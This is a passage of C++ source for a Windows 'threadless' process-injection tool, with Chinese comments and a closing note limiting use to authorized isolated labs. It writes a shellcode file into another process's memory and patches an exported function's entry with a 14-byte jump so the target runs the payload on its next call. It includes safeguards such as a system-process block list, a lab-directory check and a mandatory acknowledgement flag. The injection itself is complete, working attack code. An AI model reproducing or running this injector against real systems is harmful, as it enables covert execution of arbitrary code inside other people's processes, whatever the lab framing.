    if (p.i >= txt.size() || txt[p.i] != '{') { err = "top level is not an object"; return false; }
    p.i++; p.ws();
    if (p.i < txt.size() && txt[p.i] == '}') p.i++;
    else while (true) {
        p.ws(); std::string k;
        if (!p.str(k)) { err = p.err; return false; }
        if (out.count(k)) { err = "duplicate key"; return false; }
        p.ws(); if (p.i >= txt.size() || txt[p.i] != ':') { err = "expected ':'"; return false; }
        p.i++; p.ws(); if (p.i >= txt.size()) { err = "unexpected end"; return false; }
        JVal v; char c = txt[p.i]; size_t st = p.i;
        if (c == '"') { v.type = 0; if (!p.str(v.s)) { err = p.err; return false; } }
        else if (c == '-' || (c >= '0' && c <= '9')) {
            if (!p.num()) { err = p.err; return false; }
            v.type = 1; v.s = txt.substr(st, p.i - st);
        } else if (txt.compare(p.i, 4, "true") == 0) { v.type = 2; v.s = "true"; p.i += 4; }
        else if (txt.compare(p.i, 5, "false") == 0) { v.type = 2; v.s = "false"; p.i += 5; }
        else if (txt.compare(p.i, 4, "null") == 0) { v.type = 3; v.s = "null"; p.i += 4; }
        else if (!p.val(1)) { err = p.err; return false; }
        out[k] = v; p.ws();
        if (p.i >= txt.size()) { err = "unterminated object"; return false; }
        if (txt[p.i] == ',') { p.i++; continue; }
        if (txt[p.i] == '}') { p.i++; break; }
        err = "expected ',' or '}'"; return false;
    }
    p.ws(); if (p.i != txt.size()) { err = "trailing content"; return false; }
    return true;
}
static bool parse_u32(const std::string& s, uint32_t& v) {
    if (s.empty()) return false;
    for (char c : s) if (c < '0' || c > '9') return false;
    unsigned long long x = 0;
    for (char c : s) { x = x * 10ULL + (unsigned)(c - '0'); if (x > 0xFFFFFFFFULL) return false; }
    v = (uint32_t)x; return true;
}
// ------------------------------ 配置合并与校验 ------------------------------
struct Cli {
    bool help = false, selftest = false, lab_ack = false, keep_alloc = true;
    bool pid_set = false, sc_set = false, log_set = false, cfg_set = false;
    uint32_t pid = 0, wait_ms = 5000, settle_ms = 200;
    std::string sc, log, cfg, module = "cskf_lab_target.dll", exp = "lab_tick", lab_dir = "./lab";
};
struct Opt {
    uint32_t pid = CSKF_TARGET_PID_DEFAULT, wait_ms = 5000, settle_ms = 200;
    std::string sc = CSKF_SHELLCODE_FILE_DEFAULT, log = CSKF_LOG_LEVEL_DEFAULT;
    std::string cfg = CSKF_CONFIG_DEFAULT, module = "cskf_lab_target.dll";
    std::string exp = "lab_tick", lab_dir = "./lab";
    bool keep_alloc = true;
};
static int log_rank(const std::string& s) {
    if (s == "DEBUG") return 0; if (s == "INFO") return 1;
    if (s == "WARN") return 2; if (s == "ERROR") return 3;
    return -1;
}
static int parse_cli(int argc, wchar_t** argv, Cli& c) { // CLI 语法错误统一归退出码 1（E_ARG）
    for (int i = 1; i < argc; i++) {
        std::string a = w8u(argv[i]);
        if (a == "--help") { c.help = true; continue; }
        if (a == "--selftest") { c.selftest = true; continue; }
        if (a == "--lab-ack") { c.lab_ack = true; continue; }
        if (a == "--free-alloc") { c.keep_alloc = false; continue; }
        static const char* opts[] = { "--pid", "--shellcode", "--log-level", "--config",
            "--module", "--export", "--lab-dir", "--wait-ms", "--settle-ms" };
        bool known = false;
        for (const char* o : opts) if (a == o) { known = true; break; }
        if (!known) { log_line("ERROR", 3, "fatal", 1, "unknown argument: " + a, "E_ARG"); return 1; }
        if (i + 1 >= argc) { log_line("ERROR", 3, "fatal", 1, "missing value for " + a, "E_ARG"); return 1; }
        std::string v = w8u(argv[++i]);
        if (a == "--pid") {
            if (!parse_u32(v, c.pid)) { log_line("ERROR", 3, "fatal", 1, "--pid must be decimal uint32", "E_ARG"); return 1; }
            c.pid_set = true;
        } else if (a == "--wait-ms") {
            if (!parse_u32(v, c.wait_ms) || c.wait_ms < 100 || c.wait_ms > 600000) { log_line("ERROR", 3, "fatal", 1, "--wait-ms out of range 100..600000", "E_ARG"); return 1; }
        } else if (a == "--settle-ms") {
            if (!parse_u32(v, c.settle_ms) || c.settle_ms > 60000) { log_line("ERROR", 3, "fatal", 1, "--settle-ms out of range 0..60000", "E_ARG"); return 1; }
        } else if (a == "--shellcode") { c.sc = v; c.sc_set = true; }
        else if (a == "--log-level") { c.log = v; c.log_set = true; }
        else if (a == "--config") { c.cfg = v; c.cfg_set = true; }
        else if (a == "--module") c.module = v;
        else if (a == "--export") c.exp = v;
        else if (a == "--lab-dir") c.lab_dir = v;
    }
    return 0;
}
// D02 第 3.2/6.6 节：编译宏 -> JSON -> CSKF_* 环境变量 -> 命令行；配置入口本身同样四级解析。
static int resolve(const Cli& c, Opt& o) {
    const char* ec = std::getenv("CSKF_CONFIG");
    bool explicit_cfg = c.cfg_set || (ec && *ec);
    std::string cp = c.cfg_set ? c.cfg : ((ec && *ec) ? ec : CSKF_CONFIG_DEFAULT);
    o.cfg = cp;
    std::wstring cw = u8w(cp);
    if (cw.empty() || cw.size() > 260) { log_fail(1, "E_ARG", "config.load", "config path invalid"); return 1; }
    std::vector<uint8_t> raw; DWORD err = 0;
    bool ok = read_file(cw, 1048576ULL, raw, err);
    if (!ok) {
        if (explicit_cfg) { log_fail(1, "E_ARG", "config.load", "explicit config missing or unreadable", err); return 1; }
        if (err != ERROR_FILE_NOT_FOUND && err != ERROR_PATH_NOT_FOUND) { log_win("config.load", err, "read config"); return 2; }
        log_line("INFO", 1, "config.load", 0, "default config not found; using env and macro layer");
    } else {
        std::map<std::string, JVal> m; std::string je;
        if (raw.empty() || !parse_json_object(std::string((const char*)raw.data(), raw.size()), m, je)) {
            log_fail(3, "E_JSON", "config.load", "invalid JSON config: " + je); return 3;
        }
        size_t unknown = 0;
        for (const auto& kv : m) {
            const std::string& k = kv.first; const JVal& v = kv.second;
            if (k == "target_pid") {
                if (v.type != 1 || !parse_u32(v.s, o.pid)) { log_fail(3, "E_VERIFY", "config.load", "target_pid must be decimal integer"); return 3; }
            } else if (k == "shellcode_file") {
                if (v.type != 0 || !valid_utf8(v.s)) { log_fail(3, "E_VERIFY", "config.load", "shellcode_file must be UTF-8 string"); return 3; }
                o.sc = v.s;
            } else if (k == "log_level") {
                if (v.type != 0 || log_rank(v.s) < 0) { log_fail(3, "E_VERIFY", "config.load", "log_level enum invalid"); return 3; }
                o.log = v.s;
            } else unknown++; // 未知字段忽略，只记计数不打印字段值（D02 第 3.1 节）
        }
        if (unknown) log_line("WARN", 2, "config.unknown", 0, "ignored unknown JSON fields: count=" + std::to_string(unknown));
    }
    uint32_t v32 = 0;
    if (const char* e = std::getenv("CSKF_TARGET_PID"); e && *e) {
        if (!parse_u32(e, v32)) { log_fail(3, "E_VERIFY", "fatal", "CSKF_TARGET_PID is not decimal uint32"); return 3; }
        o.pid = v32;
    }
    if (const char* e = std::getenv("CSKF_SHELLCODE_FILE"); e && *e) {
        if (!valid_utf8(e)) { log_fail(3, "E_VERIFY", "fatal", "CSKF_SHELLCODE_FILE is not UTF-8"); return 3; }
        o.sc = e;
    }
    if (const char* e = std::getenv("CSKF_LOG_LEVEL"); e && *e) {
        if (log_rank(e) < 0) { log_fail(3, "E_VERIFY", "fatal", "CSKF_LOG_LEVEL enum invalid"); return 3; }
        o.log = e;
    }
    if (c.pid_set) o.pid = c.pid;
    if (c.sc_set) o.sc = c.sc;
    if (c.log_set) o.log = c.log;
    o.wait_ms = c.wait_ms; o.settle_ms = c.settle_ms; o.keep_alloc = c.keep_alloc;
    o.module = c.module; o.exp = c.exp; o.lab_dir = c.lab_dir;
    // 最终合并值统一校验，按 D02 第 5.1 节返回 0-4。
    if (o.pid == 0 || o.pid == 4 || o.pid == GetCurrentProcessId()) { log_fail(1, "E_ARG", "fatal", "TARGET_PID must be explicit and not 4 or current PID"); return 1; }
    if (o.sc.empty() || !valid_utf8(o.sc) || u8w(o.sc).empty() || u8w(o.sc).size() > 260) { log_fail(1, "E_ARG", "fatal", "SHELLCODE_FILE path invalid or longer than 260 chars"); return 1; }
    auto ident = [](const std::string& s) {
        if (s.empty() || s.size() > 128) return false;
        for (char ch : s) {
            bool b = (ch >= 'A' && ch <= 'Z') || (ch >= 'a' && ch <= 'z') ||
                     (ch >= '0' && ch <= '9') || ch == '_' || ch == '.' || ch == '-';
            if (!b) return false;
        }
        return true;
    };
    if (log_rank(o.log) < 0 || !ident(o.module) || !ident(o.exp) || o.lab_dir.empty() || u8w(o.lab_dir).empty() || u8w(o.lab_dir).size() > 260) { log_fail(1, "E_ARG", "fatal", "LOG_LEVEL, --module, --export or --lab-dir invalid"); return 1; }
    gRank = log_rank(o.log);
    log_line("INFO", 1, "config.loaded", 0, "config loaded: pid=" + std::to_string(o.pid) +
             " wait_ms=" + std::to_string(o.wait_ms) + " log_level=" + o.log +
             " module=" + o.module + " export=" + o.exp);
    return 0;
}
// ------------------------------ 目标护栏与模块/导出解析 ------------------------------
static bool forbidden_image(const std::wstring& path) {
    static const wchar_t* bad[] = { L"system", L"csrss.exe", L"smss.exe", L"wininit.exe",
        L"services.exe", L"winlogon.exe", L"lsass.exe", L"svchost.exe", L"explorer.exe", L"dwm.exe" };
    std::wstring l(path);
    std::transform(l.begin(), l.end(), l.begin(), [](wchar_t c) { return (wchar_t)towlower(c); });
    size_t p = l.find_last_of(L"\\/");
    std::wstring base = (p == std::wstring::npos) ? l : l.substr(p + 1);
    for (const wchar_t* b : bad) if (base == b) return true;
    return l.find(L"\\windows\\system32\\") != std::wstring::npos ||
           l.find(L"\\windows\\syswow64\\") != std::wstring::npos ||
           l.find(L"\\windows\\winsxs\\") != std::wstring::npos;
}
static std::wstring abs_dir(const std::wstring& p) {
    wchar_t b[MAX_PATH]; DWORD n = GetFullPathNameW(p.c_str(), MAX_PATH, b, nullptr);
    return (n > 0 && n < MAX_PATH) ? std::wstring(b, n) : std::wstring();
}
static bool under_dir(const std::wstring& full, const std::wstring& dir) { // 大小写不敏感前缀
    std::wstring a(full), b(dir);
    std::transform(a.begin(), a.end(), a.begin(), [](wchar_t c) { return (wchar_t)towlower(c); });
    std::transform(b.begin(), b.end(), b.begin(), [](wchar_t c) { return (wchar_t)towlower(c); });
    while (!b.empty() && (b.back() == L'\\' || b.back() == L'/')) b.pop_back();
    return a.size() > b.size() && a.compare(0, b.size(), b) == 0 &&
           (a[b.size()] == L'\\' || a[b.size()] == L'/');
}
struct ModInfo { std::wstring path; uintptr_t base = 0; };
// Toolhelp32 只依赖 kernel32；强制模块路径位于自建 --lab-dir 下，防止误改系统或第三方 DLL。
static bool find_lab_module(DWORD pid, const std::wstring& name, const std::wstring& lab,
                            ModInfo& out, DWORD& err) {
    HANDLE snap = CreateToolhelp32Snapshot(TH32CS_SNAPMODULE, pid);
    if (snap == INVALID_HANDLE_VALUE) { err = GetLastError(); return false; }
    MODULEENTRY32W me{}; me.dwSize = sizeof(me); bool found = false;
    for (BOOL ok = Module32FirstW(snap, &me); ok; ok = Module32NextW(snap, &me)) {
        if (_wcsicmp(me.szModule, name.c_str()) != 0) continue;
        std::wstring p(me.szExePath);
        if (!under_dir(p, lab)) continue;
        out.path = p; out.base = (uintptr_t)me.modBaseAddr; found = true; break;
    }
    err = found ? 0 : ERROR_NOT_FOUND; CloseHandle(snap); return found;
}
static bool rread(HANDLE hp, uintptr_t a, void* b, size_t n) { // 核对实际传输字节数
    SIZE_T got = 0;
    return ReadProcessMemory(hp, (LPCVOID)a, b, n, &got) && got == n;
}
static bool rwrite(HANDLE hp, uintptr_t a, const void* b, size_t n) {
    SIZE_T got = 0;
    return WriteProcessMemory(hp, (LPVOID)a, b, n, &got) && got == n;
}
struct ExpInfo { uintptr_t entry = 0; uint32_t rva = 0, text_rva = 0, text_raw = 0, text_size = 0; };
// 从远程模块基址逐级解析 PE32+ 导出表；拒绝转发导出与不满足 14 字节补丁空间的入口。
static bool find_export(HANDLE hp, const ModInfo& m, const std::string& exp_name,
                        ExpInfo& out, std::string& why) {
    uint8_t dos[64];
    if (!rread(hp, m.base, dos, 64)) { why = "read DOS header failed"; return false; }
    if (dos[0] != 'M' || dos[1] != 'Z') { why = "bad DOS signature"; return false; }
    uint32_t lf = 0; std::memcpy(&lf, dos + 0x3C, 4);
    if (lf < 0x40 || lf > 0x10000) { why = "bad e_lfanew"; return false; }
    IMAGE_NT_HEADERS64 nt{};
    if (!rread(hp, m.base + lf, &nt, sizeof nt)) { why = "read NT headers failed"; return false; }
    if (nt.Signature != IMAGE_NT_SIGNATURE || nt.FileHeader.Machine != IMAGE_FILE_MACHINE_AMD64 ||
        nt.OptionalHeader.Magic != IMAGE_NT_OPTIONAL_HDR64_MAGIC ||
        nt.FileHeader.SizeOfOptionalHeader < sizeof(IMAGE_OPTIONAL_HEADER64)) {
        why = "module is not PE32+ AMD64"; return false;
    }
    if (nt.OptionalHeader.NumberOfRvaAndSizes <= IMAGE_DIRECTORY_ENTRY_EXPORT) {
        why = "no export data directory"; return false;
    }
    uint32_t edRva = nt.OptionalHeader.DataDirectory[IMAGE_DIRECTORY_ENTRY_EXPORT].VirtualAddress;
    uint32_t edSz = nt.OptionalHeader.DataDirectory[IMAGE_DIRECTORY_ENTRY_EXPORT].Size;
    if (!edRva || !edSz) { why = "empty export directory"; return false; }
    IMAGE_EXPORT_DIRECTORY ed{};
    if (!rread(hp, m.base + edRva, &ed, sizeof ed)) { why = "read export directory failed"; return false; }
    if (!ed.NumberOfNames || !ed.AddressOfNames || !ed.AddressOfNameOrdinals ||
        !ed.AddressOfFunctions || ed.NumberOfNames > 65536 || ed.NumberOfFunctions > 65536) {
        why = "malformed export directory"; return false;
    }
    std::vector<uint32_t> names(ed.NumberOfNames), ords(ed.NumberOfNames), funcs(ed.NumberOfFunctions);
    if (!rread(hp, m.base + ed.AddressOfNames, names.data(), names.size() * 4) ||
        !rread(hp, m.base + ed.AddressOfNameOrdinals, ords.data(), ords.size() * 4) ||
        !rread(hp, m.base + ed.AddressOfFunctions, funcs.data(), funcs.size() * 4)) {
        why = "read export arrays failed"; return false;
    }
    uint32_t ord = 0; bool hit = false;
    for (uint32_t i = 0; i < ed.NumberOfNames; i++) {
        // 名称字符串须在导出目录内；逐字节读避免跨页整块读失败，上限 255 字节。
        if (names[i] < edRva || names[i] >= edRva + edSz) continue;
        char nb[256] = {};
        bool ok = true;
        for (size_t k = 0; k < 255; k++) {
            uint8_t ch = 0;
            if (!rread(hp, m.base + names[i] + k, &ch, 1)) { ok = false; break; }
            if (ch == 0) break;
            nb[k] = (char)ch;
        }
        if (ok && exp_name == nb) { ord = ords[i]; hit = true; break; }
    }
    if (!hit || ord >= ed.NumberOfFunctions) { why = "export not found or ordinal invalid"; return false; }
    uint32_t frva = funcs[ord];
    if (!frva) { why = "zero function RVA"; return false; }
    // 转发导出的函数 RVA 落在导出目录区间内，本工具不支持跟随转发。
    if (frva >= edRva && frva < edRva + edSz) { why = "forwarded export is not supported"; return false; }
    uint16_t nsec = nt.FileHeader.NumberOfSections;
    if (!nsec || nsec > 96) { why = "bad section count"; return false; }
    std::vector<IMAGE_SECTION_HEADER> sec(nsec);
    uintptr_t secOff = m.base + lf + 4 + sizeof(IMAGE_FILE_HEADER) + nt.FileHeader.SizeOfOptionalHeader;
    if (!rread(hp, secOff, sec.data(), sec.size() * sizeof(IMAGE_SECTION_HEADER))) {
        why = "read section table failed"; return false;
    }
    for (const auto& s : sec) {
        char nm[9] = {}; std::memcpy(nm, s.Name, 8);
        if (std::strcmp(nm, ".text") != 0) continue;
        // 可用长度取 min(SizeOfRawData, VirtualSize)，并保证 14 字节补丁不越界。
        uint32_t usable = std::min(s.SizeOfRawData, s.Misc.VirtualSize);
        if ((s.Characteristics & (IMAGE_SCN_CNT_CODE | IMAGE_SCN_MEM_EXECUTE)) &&
            frva >= s.VirtualAddress && (uint64_t)(frva - s.VirtualAddress) + 14 <= usable) {
            out.entry = m.base + frva; out.rva = frva;
            out.text_rva = s.VirtualAddress; out.text_raw = s.PointerToRawData; out.text_size = usable;
            return true;
        }
    }
    why = "export entry not inside .text with >=14 usable bytes"; return false;
}
// 导出函数完整性校验：远程入口 14 字节须与自建 DLL 磁盘副本一致，排除已有钩子或热补丁。
static bool disk_prologue_ok(const std::wstring& path, const ExpInfo& e,
                             const uint8_t remote14[14], std::string& why) {
    std::vector<uint8_t> disk; DWORD err = 0;
    if (!read_file(path, 64ULL * 1024 * 1024, disk, err) || disk.empty()) {
        why = "read local DLL disk copy failed"; return false;
    }
    uint32_t off = e.text_raw + (e.rva - e.text_rva);
    if ((uint64_t)off + 14 > disk.size()) { why = "disk prologue offset out of range"; return false; }
    if (std::memcmp(disk.data() + off, remote14, 14) != 0) {
        why = "remote export prologue differs from disk (existing hook or wrong file)"; return false;
    }
    return true;
}
// RAII 守卫：只要 14 字节跳转已写入，任何失败与超时路径都尝试恢复原字节与原保护。
struct PatchGuard {
    HANDLE hp = nullptr; uintptr_t entry = 0, page = 0; size_t page_len = 0;
    uint8_t orig[14] = {}; DWORD old_prot = 0; bool active = false;
    bool restore() {
        if (!active || !hp) return true;
        DWORD tmp = 0, dummy = 0;
        bool ok = VirtualProtectEx(hp, (LPVOID)page, page_len, PAGE_READWRITE, &tmp) != 0;
        if (ok) ok = rwrite(hp, entry, orig, 14);
        FlushInstructionCache(hp, (LPCVOID)page, page_len);
        VirtualProtectEx(hp, (LPVOID)page, page_len, old_prot, &dummy);
        active = false; return ok;
    }
    ~PatchGuard() { if (active) restore(); }
};
// ------------------------------ 主流程 ------------------------------
static int run(const Opt& o, const std::vector<uint8_t>& sc) {
    // 目标护栏：先以 PROCESS_QUERY_LIMITED_INFORMATION 校验镜像路径与架构，
    // 再以 0x1438 打开目标（不含 PROCESS_CREATE_THREAD=0x2，即不创建远程线程）。
    HANDLE hq = OpenProcess(PROCESS_QUERY_LIMITED_INFORMATION, FALSE, o.pid);
    if (!hq) { log_win("target.check", GetLastError(), "OpenProcess(query)"); return 2; }
    wchar_t img[MAX_PATH]; DWORD imgn = MAX_PATH;
    if (!QueryFullProcessImageNameW(hq, 0, img, &imgn)) { log_win("target.check", GetLastError(), "QueryFullProcessImageNameW"); CloseHandle(hq); return 2; }
    if (forbidden_image(std::wstring(img, imgn))) { log_fail(1, "E_ARG", "target.check", "forbidden system process image"); CloseHandle(hq); return 1; }
    USHORT pm = IMAGE_FILE_MACHINE_UNKNOWN, nm = 0;
    if (!IsWow64Process2(hq, &pm, &nm)) { log_win("target.check", GetLastError(), "IsWow64Process2"); CloseHandle(hq); return 2; }
    CloseHandle(hq);
    if (pm != IMAGE_FILE_MACHINE_UNKNOWN) { log_fail(3, "E_VERIFY", "arch.fail", "target is WOW64, AMD64 shellcode required"); return 3; }
    const DWORD kAccess = PROCESS_QUERY_INFORMATION | PROCESS_QUERY_LIMITED_INFORMATION |
                          PROCESS_VM_READ | PROCESS_VM_WRITE | PROCESS_VM_OPERATION; // 0x1438
    HANDLE hp = OpenProcess(kAccess, FALSE, o.pid);
    if (!hp) { log_win("target.check", GetLastError(), "OpenProcess(vm)"); return 2; }
    log_line("INFO", 1, "target.check", 0, "target AMD64 process opened with VM access only");
    std::wstring lab = abs_dir(u8w(o.lab_dir));
    if (lab.empty()) { log_fail(1, "E_ARG", "module.found", "lab_dir cannot be resolved"); CloseHandle(hp); return 1; }
    ModInfo mod; DWORD merr = 0;
    if (!find_lab_module(o.pid, u8w(o.module), lab, mod, merr)) {
        int rc = (merr == ERROR_ACCESS_DENIED) ? 4 : 3;
        log_fail(rc, rc == 4 ? "E_PERM" : "E_VERIFY", "module.found", "lab module not found under --lab-dir", merr);
        CloseHandle(hp); return rc;
    }
    ExpInfo ex; std::string why;
    if (!find_export(hp, mod, o.exp, ex, why)) { log_fail(3, "E_VERIFY", "export.resolve", why); CloseHandle(hp); return 3; }
    uint8_t orig14[14];
    if (!rread(hp, ex.entry, orig14, 14)) { log_win("export.verify", GetLastError(), "ReadProcessMemory(export entry)"); CloseHandle(hp); return 2; }
    // 拒绝入口已是 FF 25 / E9 / EB 的既有跳转，并与磁盘 14 字节逐字节比对。
    if ((orig14[0] == 0xFF && orig14[1] == 0x25) || orig14[0] == 0xE9 || orig14[0] == 0xEB ||
        !disk_prologue_ok(mod.path, ex, orig14, why)) {
        log_fail(3, "E_VERIFY", "export.verify", why.empty() ? "export entry already patched" : why);
        CloseHandle(hp); return 3;
    }
    char eb[96];
    std::snprintf(eb, sizeof eb, "export resolved: rva=0x%lx entry=0x%llx",
                  (unsigned long)ex.rva, (unsigned long long)ex.entry);
    log_line("INFO", 1, "export.resolve", 0, eb);
    // 暂存区布局：+0 四字节零标记，+16 前导桩，其后为 <SHELLCODE_FILE> 字节。
    // 前导桩 22 字节：F3 0F 1E FA(endbr64, CET IBT) + 50(push rax) +
    // 48 B8 <8字节标记地址>(mov rax, imm64) + C7 00 01 00 00 00(mov dword[rax],1) +
    // 58(pop rax)：仅写标记，不改 rax 与标志位，随后落入用户测试桩。
    const size_t kPreludeOff = 16;
    const uint8_t kTpl[22] = { 0xF3,0x0F,0x1E,0xFA, 0x50, 0x48,0xB8,0,0,0,0,0,0,0,0,
                               0xC7,0x00,0x01,0x00,0x00,0x00, 0x58 };
    const size_t total = kPreludeOff + sizeof(kTpl) + sc.size();
    LPVOID rb = VirtualAllocEx(hp, nullptr, total, MEM_COMMIT | MEM_RESERVE, PAGE_READWRITE);
    if (!rb) { log_win("staging.ok", GetLastError(), "VirtualAllocEx"); CloseHandle(hp); return 2; }
    uintptr_t base = (uintptr_t)rb;
    uint8_t pre[sizeof(kTpl)]; std::memcpy(pre, kTpl, sizeof pre);
    uint64_t marker_addr = (uint64_t)base; // 标记位于 +0；立即数在 48 B8 之后偏移 7
    std::memcpy(pre + 7, &marker_addr, 8);
    uint8_t zero4[4] = {};
    bool sok = rwrite(hp, base, zero4, 4) &&
               rwrite(hp, base + kPreludeOff, pre, sizeof pre) &&
               rwrite(hp, base + kPreludeOff + sizeof pre, sc.data(), sc.size());
    if (!sok) { log_win("write.fail", GetLastError(), "WriteProcessMemory(staging)"); VirtualFreeEx(hp, rb, 0, MEM_RELEASE); CloseHandle(hp); return 2; }
    DWORD old_alloc = 0;
    // 暂存区 RW -> RX（W^X）：执行权限与写权限不共存；标记页仍可读回。
    if (!VirtualProtectEx(hp, rb, total, PAGE_EXECUTE_READ, &old_alloc)) {
        log_win("protect.fail", GetLastError(), "VirtualProtectEx(staging RX)"); VirtualFreeEx(hp, rb, 0, MEM_RELEASE); CloseHandle(hp); return 2;
    }
    (void)old_alloc;
    log_line("INFO", 1, "staging.ok", 0, "remote staging RX ready", "", (long long)total);
    // 14 字节 x64 绝对跳转 FF 25 00 00 00 00 <8字节小端地址> = jmp qword ptr [rip+0]。
    // 不能用 5 字节 E9 rel32：x64 下它是 RIP 相对 ±2 GiB，无法保证到达 VirtualAllocEx
    // 返回的任意 64 位地址；48 B8 <imm64>; FF E0 虽可达但破坏 rax，需额外保存恢复。
    uint8_t jmp14[14] = { 0xFF,0x25,0x00,0x00,0x00,0x00, 0,0,0,0,0,0,0,0 };
    uint64_t dst = (uint64_t)(base + kPreludeOff);
    std::memcpy(jmp14 + 6, &dst, 8);
    SYSTEM_INFO si{}; GetSystemInfo(&si);
    size_t ps = si.dwPageSize ? si.dwPageSize : 4096;
    uintptr_t page = ex.entry & ~((uintptr_t)ps - 1);
    size_t page_len = (size_t)(((ex.entry + 14 + ps - 1) & ~((uintptr_t)ps - 1)) - page); // 跨页时覆盖两页
    DWORD old_prot = 0;
    PatchGuard g;
    g.hp = hp; g.entry = ex.entry; g.page = page; g.page_len = page_len;
    std::memcpy(g.orig, orig14, 14);
    // 改模块 .text 页为 PAGE_EXECUTE_READWRITE(0x40) 并写入跳板。
    if (!VirtualProtectEx(hp, (LPVOID)page, page_len, PAGE_EXECUTE_READWRITE, &old_prot)) {
        log_win("protect.fail", GetLastError(), "VirtualProtectEx(text RWX)"); VirtualFreeEx(hp, rb, 0, MEM_RELEASE); CloseHandle(hp); return 2;
    }
    g.old_prot = old_prot; g.active = true; // 保护已改，后续失败由守卫恢复
    const DWORD exec_bits = PAGE_EXECUTE | PAGE_EXECUTE_READ |
                            PAGE_EXECUTE_READWRITE | PAGE_EXECUTE_WRITECOPY;
    if (!(old_prot & exec_bits)) { // lpflOldProtect 只返回第一页旧保护，假定 .text 各页一致
        log_fail(3, "E_VERIFY", "protect.fail", "module .text original protection is not executable");
        g.restore(); VirtualFreeEx(hp, rb, 0, MEM_RELEASE); CloseHandle(hp); return 3;
    }
    if (!rwrite(hp, ex.entry, jmp14, sizeof jmp14)) {
        log_win("write.fail", GetLastError(), "WriteProcessMemory(export entry)"); g.restore(); VirtualFreeEx(hp, rb, 0, MEM_RELEASE); CloseHandle(hp); return 2;
    }
    // 修改代码后必须刷新指令缓存，否则 CPU 可能执行旧缓存指令；失败只记 WARN。
    if (!FlushInstructionCache(hp, (LPCVOID)page, page_len)) {
        log_line("WARN", 2, "flush.warn", 0, "FlushInstructionCache failed; verify on lab host", "E_INTERNAL: FlushInstructionCache failed");
    }
    DWORD dummy = 0;
    if (!VirtualProtectEx(hp, (LPVOID)page, page_len, old_prot, &dummy)) {
        log_win("protect.fail", GetLastError(), "VirtualProtectEx(text restore)"); g.restore(); VirtualFreeEx(hp, rb, 0, MEM_RELEASE); CloseHandle(hp); return 2;
    }
    log_line("INFO", 1, "patch.ok", 0, "14-byte absolute jmp installed and module page protection restored");
    // 触发等待：不创建线程，轮询远程标记由 0 变非 0。标记置位证明自然调用已执行
    // 前导桩，但不保证测试桩已 ret 返回；--settle-ms 只是降低在途调用风险的静置期。
    uint64_t t0 = GetTickCount64();
    uint32_t marker = 0; bool hit = false, dead = false;
    while (GetTickCount64() - t0 < o.wait_ms) {
        DWORD rd = 0;
        if (!ReadProcessMemory(hp, (LPCVOID)base, &marker, 4, &rd) || rd != 4) { dead = true; break; }
        if (marker != 0) { hit = true; break; }
        if (WaitForSingleObject(hp, 0) == WAIT_OBJECT_0) { dead = true; break; }
        Sleep(20); // 20 ms 轮询间隔，避免高频读进程内存
    }
    if (dead) { // 目标已退出，地址空间由系统回收，不恢复也不释放
        log_line("WARN", 2, "trigger.target_exit", 2, "target exited during wait; skip restore and free", "E_INTERNAL");
        g.active = false; CloseHandle(hp); return 2;
    }
    if (!hit) { // 超时未调用：入口未被进入，恢复原字节与保护后释放暂存区
        bool ok = g.restore();
        log_line(ok ? "INFO" : "ERROR", ok ? 1 : 3, ok ? "restore.ok" : "restore.fail", 2,
                 ok ? "original bytes restored after wait timeout" : "failed to restore original bytes",
                 ok ? "E_TIMEOUT" : "E_INTERNAL");
        if (VirtualFreeEx(hp, rb, 0, MEM_RELEASE)) log_line("INFO", 1, "alloc.freed", 0, "remote staging freed");
        CloseHandle(hp); return 2;
    }
    log_line("INFO", 1, "trigger.hit", 0, "natural export call observed via remote marker");
    if (o.settle_ms) Sleep(o.settle_ms);
    if (!g.restore()) { // 恢复失败时不释放暂存区，避免打断可能仍在执行的调用
        log_line("ERROR", 3, "restore.fail", 2, "failed to restore export prologue after hit", "E_INTERNAL");
        CloseHandle(hp); return 2;
    }
    log_line("INFO", 1, "restore.ok", 0, "original 14 bytes and page protection restored");
    if (o.keep_alloc) {
        // 默认保留暂存区：入口已恢复，但无法确认最后一个进入前导桩的调用已 ret，
        // 提前 VirtualFreeEx 会造成在途调用访问已释放页；由自建测试进程退出时回收。
        log_line("INFO", 1, "alloc.kept", 0, "remote staging intentionally kept until lab target exits");
    } else if (VirtualFreeEx(hp, rb, 0, MEM_RELEASE)) {
        log_line("INFO", 1, "alloc.freed", 0, "remote staging freed after settle");
    } else {
        log_line("WARN", 2, "alloc.freed", 2, "VirtualFreeEx failed; staging left in target", "E_INTERNAL: VirtualFreeEx failed");
    }
    CloseHandle(hp); return 0;
}
int wmain(int argc, wchar_t** argv) {
    Cli c; int rc = parse_cli(argc, argv, c); if (rc) return rc;
    if (c.help) {
        fputs("ThreadlessInject (R-C2X-26): --pid <TARGET_PID> --shellcode <SHELLCODE_FILE> "
              "--lab-ack [--config <CONFIG_FILE>] [--log-level DEBUG|INFO|WARN|ERROR] [--module 名称] "
              "[--export 名称] [--lab-dir 路径] [--wait-ms 毫秒] [--settle-ms 毫秒] "
              "[--free-alloc] [--selftest]\n", stderr);
        return 0;
    }
    Opt o; rc = resolve(c, o); if (rc) return rc;
    // 测试桩 1 B..16 MiB；不存在归 E_NOT_FOUND(1)，空或超限归 E_VERIFY(3)，I/O 归 E_INTERNAL(2)。
    std::vector<uint8_t> sc; DWORD err = 0;
    if (!read_file(u8w(o.sc), 16ULL * 1024 * 1024, sc, err)) {
        int r = (err == ERROR_FILE_NOT_FOUND || err == ERROR_PATH_NOT_FOUND) ? 1 : 2;
        log_fail(r, r == 1 ? "E_NOT_FOUND" : "E_INTERNAL", "payload.load", "shellcode file read failed", err); return r;
    }
    if (sc.empty()) { log_fail(3, "E_VERIFY", "payload.load", "shellcode file is empty"); return 3; }
    log_line("INFO", 1, "payload.loaded", 0, "shellcode loaded", "", (long long)sc.size());
    if (c.selftest) { log_line("INFO", 1, "selftest.ok", 0, "selftest passed: config and shellcode verified; no process touched"); return 0; }
    if (!c.lab_ack) { log_fail(1, "E_ARG", "fatal", "missing --lab-ack for authorized isolated lab"); return 1; }
    try { return run(o, sc); }
    catch (const std::exception& e) { log_line("ERROR", 3, "fatal", 2, std::string("unexpected exception: ") + e.what(), "E_INTERNAL"); return 2; }
    catch (...) { log_line("ERROR", 3, "fatal", 2, "unexpected non-standard exception", "E_INTERNAL"); return 2; }
}
```
条件：仅在已授权隔离靶场、自有测试虚拟机或自建测试进程使用；`<TARGET_PID>` 须为同架构自建测试进程且稳定调用自建 `--lab-dir` 内测试 DLL 的 `--export`；`<SHELLCODE_FILE>` 为自备无害位置无关测试桩，执行前必须显式给 `--lab-ack`；`--selftest` 不打开进程、不改写内存。
